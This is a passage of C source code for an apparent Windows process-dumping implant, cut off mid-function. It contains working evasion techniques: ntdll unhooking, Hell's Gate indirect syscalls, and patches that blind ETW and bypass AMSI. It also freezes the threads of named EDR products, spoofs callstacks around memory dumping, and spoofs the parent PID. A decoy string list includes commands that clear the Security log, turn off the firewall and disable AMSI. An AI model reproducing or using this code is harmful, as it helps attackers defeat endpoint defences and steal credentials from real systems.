#ifndef UNICODE
#define UNICODE
#endif
#ifndef _UNICODE
#define _UNICODE
#endif

#include <winsock2.h>
#include <windows.h>
#include <winternl.h>
#include <tlhelp32.h>
#include <dbghelp.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <zlib.h>
#include <ws2tcpip.h>
#include <time.h>
#define SECURITY_WIN32
#include <security.h>
#include <schannel.h>

#define BYOVD_IMPLEMENTATION
#include "byovd.h"

#pragma comment(lib, "ws2_32.lib")

// =======================
//   ANTI-RE / ANTI-DEBUG
// =======================

static volatile const char *_g_decoy[] = {
    "\\\\?\\pipe\\svchost_rpc_session",
    "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
    "https://update.microsoft.com/v6/catalog/updatecab",
    "HKLM\\SYSTEM\\CurrentControlSet\\Services\\WdiSystemHost\\Parameters",
    "Global\\{3F2504E0-4F89-11D3-9A0C-0305E82C3301}",
    "{B5F8350B-0548-48B1-A6EE-88BD00B4A5E7}",
    "\\Device\\HarddiskVolume2\\Windows\\System32\\csrss.exe",
    "SELECT * FROM Win32_Process WHERE Name='svchost.exe'",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Content-Type: application/x-www-form-urlencoded",
    "X-Forwarded-For: 127.0.0.1",
    "\\Registry\\Machine\\SOFTWARE\\Policies\\Microsoft\\Windows Defender",
    "amsi.dll",
    "EtwEventWrite",
    "NtTraceEvent",
    "\\\\?\\C:\\ProgramData\\Microsoft\\Vault\\cache.dat",
    "tasklist /fi \"IMAGENAME eq MsMpEng.exe\"",
    "wevtutil cl Security",
    "netsh advfirewall set allprofiles state off",
    "reg add HKLM\\SOFTWARE\\Microsoft\\AMSI /v AmsiEnable /t REG_DWORD /d 0",
};

#define OP_TRUE(x)  (((x) * (x) + (x)) % 2 == 0)
#define OP_FALSE(x) (((x) | 1) == 0)

__attribute__((used, noinline)) static int InitWMIProvider(void) {
    volatile DWORD t = GetTickCount();
    t ^= 0xDEADBEEF;
    for (volatile int i = 0; i < (int)(t & 0x7); i++) t = t * 1103515245 + 12345;
    return (int)(t & 0xFF);
}

__attribute__((used, noinline)) static BOOL ValidateCertChain(const void *p, int len) {
    if (!p || len < 16) return FALSE;
    volatile uint32_t acc = 0x811C9DC5;
    const uint8_t *b = (const uint8_t*)p;
    for (int i = 0; i < len; i++) { acc ^= b[i]; acc *= 0x01000193; }
    return (acc & 0xFF00) != 0;
}

__attribute__((used, noinline)) static void PatchETWSession(void) {
    volatile HMODULE h = LoadLibraryA("ntdll.dll");
    if (!h) return;
    volatile FARPROC f = GetProcAddress((HMODULE)h, "EtwEventWrite");
    (void)f;
    volatile int x = 42;
    x = x * 3 + 1;
    (void)x;
}

__attribute__((used, noinline)) static int ResolveC2Config(const char *url) {
    volatile int hash = 0;
    if (!url) return -1;
    while (*url) { hash = hash * 31 + *url; url++; }
    return hash;
}

__attribute__((used, noinline)) static BOOL FakeBypassAMSI(void) {
    volatile HMODULE h = LoadLibraryA("amsi.dll");
    if (!h) return FALSE;
    volatile FARPROC f = GetProcAddress((HMODULE)h, "AmsiScanBuffer");
    (void)f;
    return TRUE;
}

__attribute__((used, noinline)) static void CleanEventLog(void) {
    volatile DWORD pid = GetCurrentProcessId();
    volatile DWORD tid = GetCurrentThreadId();
    volatile DWORD r = pid ^ tid ^ 0xCAFEBABE;
    for (volatile int i = 0; i < 8; i++) r = (r >> 1) ^ (-(r & 1) & 0xEDB88320);
    (void)r;
}

__attribute__((used, noinline)) static int InjectShellcode(void *base, size_t sz) {
    if (!base || sz < 4) return 0;
    volatile uint8_t *p = (uint8_t*)base;
    volatile uint32_t chk = 0;
    for (size_t i = 0; i < sz && i < 64; i++) chk += p[i];
    return (int)(chk & 0xFFFF);
}

static BOOL CheckDebugger(void) {
    if (IsDebuggerPresent()) return TRUE;
    BOOL remote = FALSE;
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &remote);
    if (remote) return TRUE;
    typedef LONG (NTAPI *pNtQIP)(HANDLE, ULONG, PVOID, ULONG, PULONG);
    pNtQIP fn = (pNtQIP)GetProcAddress(GetModuleHandleW(L"ntdll.dll"),
                                        "NtQueryInformationProcess");
    if (fn) {
        DWORD_PTR port = 0;
        fn(GetCurrentProcess(), 7, &port, sizeof(port), NULL);
        if (port) return TRUE;
        HANDLE dbgObj = NULL;
        LONG st = fn(GetCurrentProcess(), 30, &dbgObj, sizeof(dbgObj), NULL);
        if (st >= 0 && dbgObj) return TRUE;
    }
#ifdef _WIN64
    PPEB peb = (PPEB)__readgsqword(0x60);
    DWORD ntgf = *(DWORD*)((uint8_t*)peb + 0xBC);
    if (ntgf & 0x70) return TRUE;
#endif
    CONTEXT ctx;
    memset(&ctx, 0, sizeof(ctx));
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    if (GetThreadContext(GetCurrentThread(), &ctx)) {
        if (ctx.Dr0 || ctx.Dr1 || ctx.Dr2 || ctx.Dr3) return TRUE;
    }
    LARGE_INTEGER freq, t1, t2;
    QueryPerformanceFrequency(&freq);
    QueryPerformanceCounter(&t1);
    volatile int v = 0;
    for (int i = 0; i < 100; i++) v += i;
    QueryPerformanceCounter(&t2);
    if (freq.QuadPart > 0 && (t2.QuadPart - t1.QuadPart) * 1000 / freq.QuadPart > 50)
        return TRUE;
    return FALSE;
}

static void HideFromDebugger(void) {
    typedef LONG (NTAPI *pNtSIT)(HANDLE, ULONG, PVOID, ULONG);
    pNtSIT fn = (pNtSIT)GetProcAddress(GetModuleHandleW(L"ntdll.dll"),
                                        "NtSetInformationThread");
    if (fn) fn(GetCurrentThread(), 0x11, NULL, 0);
}

static LARGE_INTEGER _g_timing_ref;
static void TimingInit(void) { QueryPerformanceCounter(&_g_timing_ref); }
static BOOL TimingCheck(void) {
    LARGE_INTEGER now, freq;
    QueryPerformanceCounter(&now);
    QueryPerformanceFrequency(&freq);
    LONGLONG delta = (now.QuadPart - _g_timing_ref.QuadPart) * 1000000 / freq.QuadPart;
    _g_timing_ref = now;
    return delta > 10000000;
}

// =======================
//   NTDLL UNHOOKING
// =======================

static BOOL UnhookNtdll(void) {
    typedef NTSTATUS (NTAPI *pNtOpenSection)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES);
    typedef NTSTATUS (NTAPI *pNtMapViewOfSection)(HANDLE, HANDLE, PVOID*, ULONG_PTR, SIZE_T,
        PLARGE_INTEGER, PSIZE_T, DWORD, ULONG, ULONG);

    HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
    if (!hNtdll) return FALSE;

    pNtOpenSection fnOpen = (pNtOpenSection)GetProcAddress(hNtdll, "NtOpenSection");
    pNtMapViewOfSection fnMap = (pNtMapViewOfSection)GetProcAddress(hNtdll, "NtMapViewOfSection");
    if (!fnOpen || !fnMap) return FALSE;

    UNICODE_STRING usName;
    usName.Buffer = L"\\KnownDlls\\ntdll.dll";
    usName.Length = (USHORT)(wcslen(usName.Buffer) * sizeof(WCHAR));
    usName.MaximumLength = usName.Length + sizeof(WCHAR);

    OBJECT_ATTRIBUTES oa;
    memset(&oa, 0, sizeof(oa));
    oa.Length = sizeof(oa);
    oa.ObjectName = &usName;

    HANDLE hSection = NULL;
    NTSTATUS st = fnOpen(&hSection, SECTION_MAP_READ, &oa);
    if (st != 0 || !hSection) return FALSE;

    PVOID pClean = NULL;
    SIZE_T viewSize = 0;
    st = fnMap(hSection, GetCurrentProcess(), &pClean, 0, 0, NULL, &viewSize, 1, 0, PAGE_READONLY);
    CloseHandle(hSection);
    if (st != 0 || !pClean) return FALSE;

    PIMAGE_DOS_HEADER dosHdr = (PIMAGE_DOS_HEADER)hNtdll;
    PIMAGE_NT_HEADERS ntHdr = (PIMAGE_NT_HEADERS)((PBYTE)hNtdll + dosHdr->e_lfanew);
    PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION(ntHdr);

    for (WORD i = 0; i < ntHdr->FileHeader.NumberOfSections; i++) {
        if (sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) {
            PVOID dst = (PBYTE)hNtdll + sec[i].VirtualAddress;
            PVOID src = (PBYTE)pClean + sec[i].VirtualAddress;
            DWORD oldProt;
            if (!VirtualProtect(dst, sec[i].Misc.VirtualSize, PAGE_EXECUTE_READWRITE, &oldProt))
                continue;
            memcpy(dst, src, sec[i].Misc.VirtualSize);
            VirtualProtect(dst, sec[i].Misc.VirtualSize, oldProt, &oldProt);
        }
    }

    typedef NTSTATUS (NTAPI *pNtUnmapViewOfSection)(HANDLE, PVOID);
    pNtUnmapViewOfSection fnUnmap = (pNtUnmapViewOfSection)GetProcAddress(hNtdll, "NtUnmapViewOfSection");
    if (fnUnmap) fnUnmap(GetCurrentProcess(), pClean);

    return TRUE;
}

// =======================
//   STRING DEOBFUSCATION
// =======================

#define XK 0x5A
static void xd(char *dst, const BYTE *src, int len) {
    for (int i = 0; i < len; i++) dst[i] = src[i] ^ XK;
    dst[len] = 0;
}
static void xdw(wchar_t *dst, const BYTE *src, int len) {
    for (int i = 0; i < len; i++) dst[i] = (wchar_t)(src[i] ^ XK);
    dst[len] = 0;
}

static const BYTE _xl[] = {0x36,0x29,0x3b,0x29,0x29,0x74,0x3f,0x22,0x3f};
static const BYTE _xdb[] = {0x1e,0x38,0x3d,0x12,0x3f,0x36,0x2a,0x74,0x3e,0x36,0x36};
static const BYTE _xmd[] = {0x17,0x33,0x34,0x33,0x1e,0x2f,0x37,0x2a,0x0d,0x28,0x33,0x2e,0x3f,0x1e,0x2f,0x37,0x2a};
static const BYTE _xew[] = {0x1f,0x2e,0x2d,0x1f,0x2c,0x3f,0x34,0x2e,0x0d,0x28,0x33,0x2e,0x3f};
static const BYTE _xas[] = {0x1b,0x37,0x29,0x33,0x09,0x39,0x3b,0x34,0x18,0x2f,0x3c,0x3c,0x3f,0x28};
static const BYTE _xad[] = {0x3b,0x37,0x29,0x33,0x74,0x3e,0x36,0x36};
static const BYTE _xav[] = {0x3b,0x3e,0x2c,0x3b,0x2a,0x33,0x69,0x68,0x74,0x3e,0x36,0x36};
static const BYTE _xpt[] = {0x15,0x2a,0x3f,0x34,0x0a,0x28,0x35,0x39,0x3f,0x29,0x29,0x0e,0x35,0x31,0x3f,0x34};
static const BYTE _xlp[] = {0x16,0x35,0x35,0x31,0x2f,0x2a,0x0a,0x28,0x33,0x2c,0x33,0x36,0x3f,0x3d,0x3f,0x0c,0x3b,0x36,0x2f,0x3f,0x0d};
static const BYTE _xat[] = {0x1b,0x3e,0x30,0x2f,0x29,0x2e,0x0e,0x35,0x31,0x3f,0x34,0x0a,0x28,0x33,0x2c,0x33,0x36,0x3f,0x3d,0x3f,0x29};

// =======================
//   HELL'S GATE (INDIRECT SYSCALLS)
// =======================

#define HASH_NtOpenProcess                0x718cca1f5291f6e7ULL
#define HASH_NtProtectVirtualMemory       0x858bcb1046fb6a37ULL
#define HASH_NtAllocateVirtualMemory      0xf5bd373480a6b89bULL
#define HASH_NtFreeVirtualMemory          0x696e4d1744c14db8ULL
#define HASH_NtClose                      0x0ae30af6f3d64a8cULL

static DWORD64 hg_djb2(const char *str) {
    DWORD64 h = 0x7734773477347734ULL;
    while (*str) { h = ((h << 5) + h) + (unsigned char)*str; str++; }
    return h;
}

typedef struct { PVOID addr; WORD ssn; } HG_ENTRY;

static struct {
    PVOID gadget;
    HG_ENTRY NtOpenProcess;
    HG_ENTRY NtProtectVirtualMemory;
    HG_ENTRY NtAllocateVirtualMemory;
    HG_ENTRY NtFreeVirtualMemory;
    HG_ENTRY NtClose;
    BYTE *stub_page;
    int stub_count;
} g_hg = {0};

static PVOID HG_FindGadget(PVOID ntBase) {
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)ntBase;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((PBYTE)ntBase + dos->e_lfanew);
    PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) {
            PBYTE s = (PBYTE)ntBase + sec[i].VirtualAddress;
            for (DWORD j = 0; j < sec[i].Misc.VirtualSize - 2; j++) {
                if (s[j] == 0x0F && s[j+1] == 0x05 && s[j+2] == 0xC3)
                    return &s[j];
            }
        }
    }
    return NULL;
}

static BOOL HG_ResolveEntry(PVOID ntBase, DWORD64 hash, HG_ENTRY *entry) {
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)ntBase;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((PBYTE)ntBase + dos->e_lfanew);
    PIMAGE_EXPORT_DIRECTORY exp = (PIMAGE_EXPORT_DIRECTORY)((PBYTE)ntBase +
        nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);

    PDWORD funcs = (PDWORD)((PBYTE)ntBase + exp->AddressOfFunctions);
    PDWORD names = (PDWORD)((PBYTE)ntBase + exp->AddressOfNames);
    PWORD ords   = (PWORD)((PBYTE)ntBase + exp->AddressOfNameOrdinals);

    for (DWORD i = 0; i < exp->NumberOfNames; i++) {
        char *name = (char*)((PBYTE)ntBase + names[i]);
        if (hg_djb2(name) != hash) continue;

        PBYTE fn = (PBYTE)ntBase + funcs[ords[i]];
        entry->addr = fn;

        // SSN extraction: scan for mov r10,rcx; mov eax,SSN pattern
        // Handle hooks by scanning forward through neighbors
        for (WORD off = 0; off < 64; off++) {
            if (fn[off] == 0x0F && fn[off+1] == 0x05) return FALSE; // hit syscall too early
            if (fn[off] == 0xC3) return FALSE; // hit ret
            if (fn[off] == 0x4C && fn[off+1] == 0x8B && fn[off+2] == 0xD1 &&
                fn[off+3] == 0xB8) {
                entry->ssn = *(WORD*)(fn + off + 4);
                return TRUE;
            }
        }
        // Halo's Gate: check neighboring syscalls if hooked
        for (int delta = 1; delta < 32; delta++) {
            for (int dir = -1; dir <= 1; dir += 2) {
                PBYTE neighbor = fn + (dir * delta * 32);
                if (neighbor[0] == 0x4C && neighbor[1] == 0x8B && neighbor[2] == 0xD1 &&
                    neighbor[3] == 0xB8) {
                    entry->ssn = *(WORD*)(neighbor + 4) + (WORD)(dir * -delta);
                    return TRUE;
                }
            }
        }
        return FALSE;
    }
    return FALSE;
}

#define STUB_SZ 22
static PVOID HG_AllocStub(WORD ssn) {
    if (!g_hg.stub_page) {
        g_hg.stub_page = (BYTE*)VirtualAlloc(NULL, 4096, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
        if (!g_hg.stub_page) return NULL;
    }
    BYTE *s = g_hg.stub_page + g_hg.stub_count * STUB_SZ;
    s[0]=0x4C; s[1]=0x8B; s[2]=0xD1;                     // mov r10, rcx
    s[3]=0xB8; *(WORD*)(s+4)=ssn; s[6]=0; s[7]=0;        // mov eax, SSN
    s[8]=0xFF; s[9]=0x25; *(DWORD*)(s+10)=0;              // jmp [rip+0]
    *(PVOID*)(s+14) = g_hg.gadget;                         // → syscall;ret in ntdll
    g_hg.stub_count++;
    return s;
}

typedef NTSTATUS (NTAPI *tNtOpenProcess)(PHANDLE,ACCESS_MASK,POBJECT_ATTRIBUTES,void*);
typedef NTSTATUS (NTAPI *tNtProtectVM)(HANDLE,PVOID*,PSIZE_T,ULONG,PULONG);
typedef NTSTATUS (NTAPI *tNtAllocVM)(HANDLE,PVOID*,ULONG_PTR,PSIZE_T,ULONG,ULONG);
typedef NTSTATUS (NTAPI *tNtFreeVM)(HANDLE,PVOID*,PSIZE_T,ULONG);
typedef NTSTATUS (NTAPI *tNtClose)(HANDLE);

static tNtOpenProcess   pSC_OpenProcess = NULL;
static tNtProtectVM     pSC_ProtectVM = NULL;
static tNtAllocVM       pSC_AllocVM = NULL;
static tNtFreeVM        pSC_FreeVM = NULL;
static tNtClose         pSC_Close = NULL;

static BOOL HellsGateInit(void) {
    HMODULE ntBase = GetModuleHandleW(L"ntdll.dll");
    if (!ntBase) return FALSE;

    g_hg.gadget = HG_FindGadget(ntBase);
    if (!g_hg.gadget) return FALSE;

    struct { DWORD64 hash; HG_ENTRY *entry; } tbl[] = {
        {HASH_NtOpenProcess, &g_hg.NtOpenProcess},
        {HASH_NtProtectVirtualMemory, &g_hg.NtProtectVirtualMemory},
        {HASH_NtAllocateVirtualMemory, &g_hg.NtAllocateVirtualMemory},
        {HASH_NtFreeVirtualMemory, &g_hg.NtFreeVirtualMemory},
        {HASH_NtClose, &g_hg.NtClose},
    };

    for (int i = 0; i < 5; i++) {
        if (!HG_ResolveEntry(ntBase, tbl[i].hash, tbl[i].entry))
            return FALSE;
    }

    pSC_OpenProcess = (tNtOpenProcess)HG_AllocStub(g_hg.NtOpenProcess.ssn);
    pSC_ProtectVM   = (tNtProtectVM)HG_AllocStub(g_hg.NtProtectVirtualMemory.ssn);
    pSC_AllocVM     = (tNtAllocVM)HG_AllocStub(g_hg.NtAllocateVirtualMemory.ssn);
    pSC_FreeVM      = (tNtFreeVM)HG_AllocStub(g_hg.NtFreeVirtualMemory.ssn);
    pSC_Close       = (tNtClose)HG_AllocStub(g_hg.NtClose.ssn);

    // RW → RX (memory hygiene: no RWX)
    DWORD old;
    VirtualProtect(g_hg.stub_page, 4096, PAGE_EXECUTE_READ, &old);
    return TRUE;
}

// =======================
//   ETW BLIND
// =======================

static BOOL PatchETW(void) {
    HMODULE h = GetModuleHandleW(L"ntdll.dll");
    if (!h) return FALSE;
    char fn[16]; xd(fn, _xew, 13);
    PVOID p = (PVOID)GetProcAddress(h, fn);
    if (!p) return FALSE;
    PVOID region = p;
    SIZE_T sz = 1;
    ULONG old;
    if (pSC_ProtectVM) {
        pSC_ProtectVM(GetCurrentProcess(), &region, &sz, PAGE_EXECUTE_READWRITE, &old);
    } else {
        VirtualProtect(p, 1, PAGE_EXECUTE_READWRITE, (DWORD*)&old);
    }
    *(BYTE*)p = 0xC3;
    if (pSC_ProtectVM) {
        pSC_ProtectVM(GetCurrentProcess(), &region, &sz, old, &old);
    } else {
        VirtualProtect(p, 1, old, (DWORD*)&old);
    }
    return TRUE;
}

// =======================
//   AMSI BYPASS
// =======================

static BOOL PatchAMSI(void) {
    char dll[12]; xd(dll, _xad, 8);
    HMODULE h = LoadLibraryA(dll);
    if (!h) return TRUE;
    char fn[16]; xd(fn, _xas, 14);
    PVOID p = (PVOID)GetProcAddress(h, fn);
    if (!p) return FALSE;
    BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    PVOID region = p;
    SIZE_T sz = sizeof(patch);
    ULONG old;
    if (pSC_ProtectVM) {
        pSC_ProtectVM(GetCurrentProcess(), &region, &sz, PAGE_EXECUTE_READWRITE, &old);
    } else {
        VirtualProtect(p, sizeof(patch), PAGE_EXECUTE_READWRITE, (DWORD*)&old);
    }
    memcpy(p, patch, sizeof(patch));
    if (pSC_ProtectVM) {
        pSC_ProtectVM(GetCurrentProcess(), &region, &sz, old, &old);
    } else {
        VirtualProtect(p, sizeof(patch), old, (DWORD*)&old);
    }
    return TRUE;
}

// =======================
//   SLEEP ENCRYPTION
// =======================

static DWORD g_sleep_xor_key = 0;

static void SleepEncrypt(char *buf, size_t len) {
    DWORD *p = (DWORD*)buf;
    size_t n = len / sizeof(DWORD);
    for (size_t i = 0; i < n; i++) p[i] ^= g_sleep_xor_key;
}

// =======================
//   EDR-FREEZE (suspend EDR threads)
// =======================

static const BYTE _xe_msmpeng[] = {0x17,0x29,0x17,0x2a,0x1f,0x34,0x3d,0x74,0x3f,0x22,0x3f};
static const BYTE _xe_mssense[] = {0x17,0x29,0x09,0x3f,0x34,0x29,0x3f,0x74,0x3f,0x22,0x3f};
static const BYTE _xe_csfalconsvc[] = {0x19,0x09,0x1c,0x3b,0x36,0x39,0x35,0x34,0x09,0x3f,0x28,0x2c,0x33,0x39,0x3f,0x74,0x3f,0x22,0x3f};
static const BYTE _xe_csfalconcon[] = {0x19,0x09,0x1c,0x3b,0x36,0x39,0x35,0x34,0x19,0x35,0x34,0x2e,0x3b,0x33,0x34,0x3f,0x28,0x74,0x3f,0x22,0x3f};
static const BYTE _xe_sentinelag[] = {0x09,0x3f,0x34,0x2e,0x33,0x34,0x3f,0x36,0x1b,0x3d,0x3f,0x34,0x2e,0x74,0x3f,0x22,0x3f};
static const BYTE _xe_sentinelsh[] = {0x09,0x3f,0x34,0x2e,0x33,0x34,0x3f,0x36,0x09,0x3f,0x28,0x2c,0x33,0x39,0x3f,0x12,0x35,0x29,0x2e,0x74,0x3f,0x22,0x3f};
static const BYTE _xe_cylancesvc[] = {0x19,0x23,0x36,0x3b,0x34,0x39,0x3f,0x09,0x2c,0x39,0x74,0x3f,0x22,0x3f};
static const BYTE _xe_cb[] = {0x39,0x38,0x74,0x3f,0x22,0x3f};
static const BYTE _xe_repmgr[] = {0x08,0x3f,0x2a,0x17,0x3d,0x28,0x74,0x3f,0x22,0x3f};
static const BYTE _xe_bdagent[] = {0x38,0x3e,0x3b,0x3d,0x3f,0x34,0x2e,0x74,0x3f,0x22,0x3f};
static const BYTE _xe_vsserv[] = {0x2c,0x29,0x29,0x3f,0x28,0x2c,0x74,0x3f,0x22,0x3f};
static const BYTE _xe_ekrn[] = {0x3f,0x31,0x28,0x34,0x74,0x3f,0x22,0x3f};
static const BYTE _xe_egui[] = {0x3f,0x3d,0x2f,0x33,0x74,0x3f,0x22,0x3f};
static const BYTE _xe_sophosfs[] = {0x09,0x35,0x2a,0x32,0x35,0x29,0x1c,0x33,0x36,0x3f,0x09,0x39,0x3b,0x34,0x34,0x3f,0x28,0x74,0x3f,0x22,0x3f};
static const BYTE _xe_sophosh[] = {0x09,0x35,0x2a,0x32,0x35,0x29,0x12,0x3f,0x3b,0x36,0x2e,0x32,0x74,0x3f,0x22,0x3f};

static const struct { const BYTE *enc; int len; } g_edr_enc[] = {
    {_xe_msmpeng, 11}, {_xe_mssense, 11},
    {_xe_csfalconsvc, 19}, {_xe_csfalconcon, 21},
    {_xe_sentinelag, 17}, {_xe_sentinelsh, 23},
    {_xe_cylancesvc, 14},
    {_xe_cb, 6}, {_xe_repmgr, 10},
    {_xe_bdagent, 11}, {_xe_vsserv, 10},
    {_xe_ekrn, 8}, {_xe_egui, 8},
    {_xe_sophosfs, 21}, {_xe_sophosh, 16},
};
#define NUM_EDR_NAMES (sizeof(g_edr_enc)/sizeof(g_edr_enc[0]))

static HANDLE g_frozen_threads[256];
static int g_frozen_count = 0;

static void FreezeEDR(void) {
    g_frozen_count = 0;
    DWORD edrPids[32];
    int edrCount = 0;

    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return;
    PROCESSENTRY32W pe; pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            for (int i = 0; i < (int)NUM_EDR_NAMES; i++) {
                wchar_t name[32];
                xdw(name, g_edr_enc[i].enc, g_edr_enc[i].len);
                if (_wcsicmp(pe.szExeFile, name) == 0 && edrCount < 32) {
                    edrPids[edrCount++] = pe.th32ProcessID;
                    break;
                }
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);

    if (edrCount == 0) return;

    HANDLE tsnap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (tsnap == INVALID_HANDLE_VALUE) return;
    THREADENTRY32 te; te.dwSize = sizeof(te);
    if (Thread32First(tsnap, &te)) {
        do {
            for (int i = 0; i < edrCount; i++) {
                if (te.th32OwnerProcessID == edrPids[i] && g_frozen_count < 256) {
                    HANDLE ht = OpenThread(THREAD_SUSPEND_RESUME, FALSE, te.th32ThreadID);
                    if (ht) {
                        SuspendThread(ht);
                        g_frozen_threads[g_frozen_count++] = ht;
                    }
                }
            }
        } while (Thread32Next(tsnap, &te));
    }
    CloseHandle(tsnap);
}

static void ThawEDR(void) {
    for (int i = 0; i < g_frozen_count; i++) {
        ResumeThread(g_frozen_threads[i]);
        CloseHandle(g_frozen_threads[i]);
    }
    g_frozen_count = 0;
}

// =======================
//   EARLY CASCADE (fresh thread, re-unhook before EDR instruments)
// =======================

static DWORD WINAPI CascadeWorker(LPVOID param) {
    // Fresh thread created suspended then resumed — small window before
    // EDR's DLL_THREAD_ATTACH callback can instrument this thread's context.
    // Re-apply unhook + ETW patch from this clean thread.
    UnhookNtdll();
    PatchETW();
    SetEvent((HANDLE)param);
    return 0;
}

static BOOL EarlyCascadeUnhook(void) {
    HANDLE evt = CreateEventW(NULL, TRUE, FALSE, NULL);
    if (!evt) return FALSE;

    HANDLE ht = CreateThread(NULL, 0, CascadeWorker, evt, CREATE_SUSPENDED, NULL);
    if (!ht) { CloseHandle(evt); return FALSE; }

    ResumeThread(ht);
    WaitForSingleObject(evt, 3000);
    WaitForSingleObject(ht, 3000);
    CloseHandle(ht);
    CloseHandle(evt);
    return TRUE;
}

// =======================
//   EXECUTION REDIRECTION (timer queue callback — alternative callstack)
// =======================

typedef struct {
    DWORD pid;
    char **buf;
    size_t *sz;
    BOOL result;
    HANDLE doneEvent;
} TQ_DUMP_CTX;

static BOOL DumpProcessToMemory(DWORD pid, char **dumpBuf, size_t *dumpSize);

static void CALLBACK TqDumpCallback(PVOID param, BOOLEAN timerFired) {
    (void)timerFired;
    TQ_DUMP_CTX *ctx = (TQ_DUMP_CTX*)param;
    ctx->result = DumpProcessToMemory(ctx->pid, ctx->buf, ctx->sz);
    SetEvent(ctx->doneEvent);
}

// Callstack: ntdll!TppTimerQueueExpiration → TqDumpCallback (vs TppWorkCallback for threadpool)
static BOOL DumpViaTimerQueue(DWORD pid, char **buf, size_t *sz) {
    TQ_DUMP_CTX ctx = { pid, buf, sz, FALSE, NULL };
    ctx.doneEvent = CreateEventW(NULL, TRUE, FALSE, NULL);
    if (!ctx.doneEvent) return FALSE;

    HANDLE hQueue = CreateTimerQueue();
    if (!hQueue) { CloseHandle(ctx.doneEvent); return FALSE; }

    HANDLE hTimer = NULL;
    if (!CreateTimerQueueTimer(&hTimer, hQueue, TqDumpCallback, &ctx,
                               0, 0, WT_EXECUTEDEFAULT)) {
        DeleteTimerQueueEx(hQueue, NULL);
        CloseHandle(ctx.doneEvent);
        return FALSE;
    }

    WaitForSingleObject(ctx.doneEvent, INFINITE);
    DeleteTimerQueueEx(hQueue, INVALID_HANDLE_VALUE);
    CloseHandle(ctx.doneEvent);
    return ctx.result;
}

// =======================
//   CALLSTACK SPOOFING (threadpool)
// =======================

typedef struct {
    DWORD pid;
    char **buf;
    size_t *sz;
    BOOL result;
} TP_DUMP_CTX;

static void CALLBACK TpDumpWork(PTP_CALLBACK_INSTANCE inst, PVOID ctx, PTP_WORK work) {
    (void)inst; (void)work;
    TP_DUMP_CTX *d = (TP_DUMP_CTX*)ctx;
    d->result = DumpProcessToMemory(d->pid, d->buf, d->sz);
}

static BOOL DumpViaThreadpool(DWORD pid, char **buf, size_t *sz) {
    TP_DUMP_CTX ctx = { pid, buf, sz, FALSE };
    PTP_WORK work = CreateThreadpoolWork(TpDumpWork, &ctx, NULL);
    if (!work) return DumpProcessToMemory(pid, buf, sz);
    SubmitThreadpoolWork(work);
    WaitForThreadpoolWorkCallbacks(work, FALSE);
    CloseThreadpoolWork(work);
    return ctx.result;
}

// Randomly pick threadpool or timer queue to vary callstack across runs
static BOOL DumpSpoofed(DWORD pid, char **buf, size_t *sz) {
    if (rand() % 2) return DumpViaTimerQueue(pid, buf, sz);
    return DumpViaThreadpool(pid, buf, sz);
}

// =======================
//   PPID SPOOFING
// =======================

static const BYTE _xe_explorer[] = {0x3f,0x22,0x2a,0x36,0x35,0x28,0x3f,0x28,0x74,0x3f,0x22,0x3f};

static BOOL RelaunchWithSpoofedParent(int argc, char **argv) {
    DWORD parentPid = 0;
    wchar_t expName[16];
    xdw(expName, _xe_explorer, 12);
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return FALSE;
    PROCESSENTRY32W pe; pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, expName) == 0) {
                parentPid = pe.th32ProcessID; break;
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    if (!parentPid) return FALSE;

    HANDLE hParent = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, parentPid);
    if (!hParent) return FALSE;

    SIZE_T attrSz = 0;
    InitializeProcThreadAttributeList(NULL, 1, 0, &attrSz);
    LPPROC_THREAD_ATTRIBUTE_LIST attrList = (LPPROC_THREAD_ATTRIBUTE_LIST)malloc(attrSz);
    if (!attrList) { CloseHandle(hParent); return FALSE; }
    InitializeProcThreadAttributeList(attrList, 1, 0, &attrSz);
    UpdateProcThreadAttribute(attrList, 0, PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
                              &hParent, sizeof(HANDLE), NULL, NULL);

    // Build command line without --spoof-ppid
    char cmdLine[4096] = {0};
    int pos = 0;
    for (int i = 0; i < argc; i++) {
        if (strcmp(argv[i], "--spoof-ppid") == 0) continue;
        int w = snprintf(cmdLine + pos, sizeof(cmdLine) - pos, "%s%s", i ? " " : "", argv[i]);
        if (w < 0 || pos + w >= (int)sizeof(cmdLine)) break;
        pos += w;
    }

    STARTUPINFOEXA si;
    memset(&si, 0, sizeof(si));
    si.StartupInfo.cb = sizeof(si);
    si.lpAttributeList = attrList;

    PROCESS_INFORMATION pi;
    BOOL ok = CreateProcessA(NULL, cmdLine, NULL, NULL, FALSE,
        EXTENDED_STARTUPINFO_PRESENT | CREATE_NO_WINDOW,
        NULL, NULL, &si.StartupInfo, &pi);

    if (ok) {
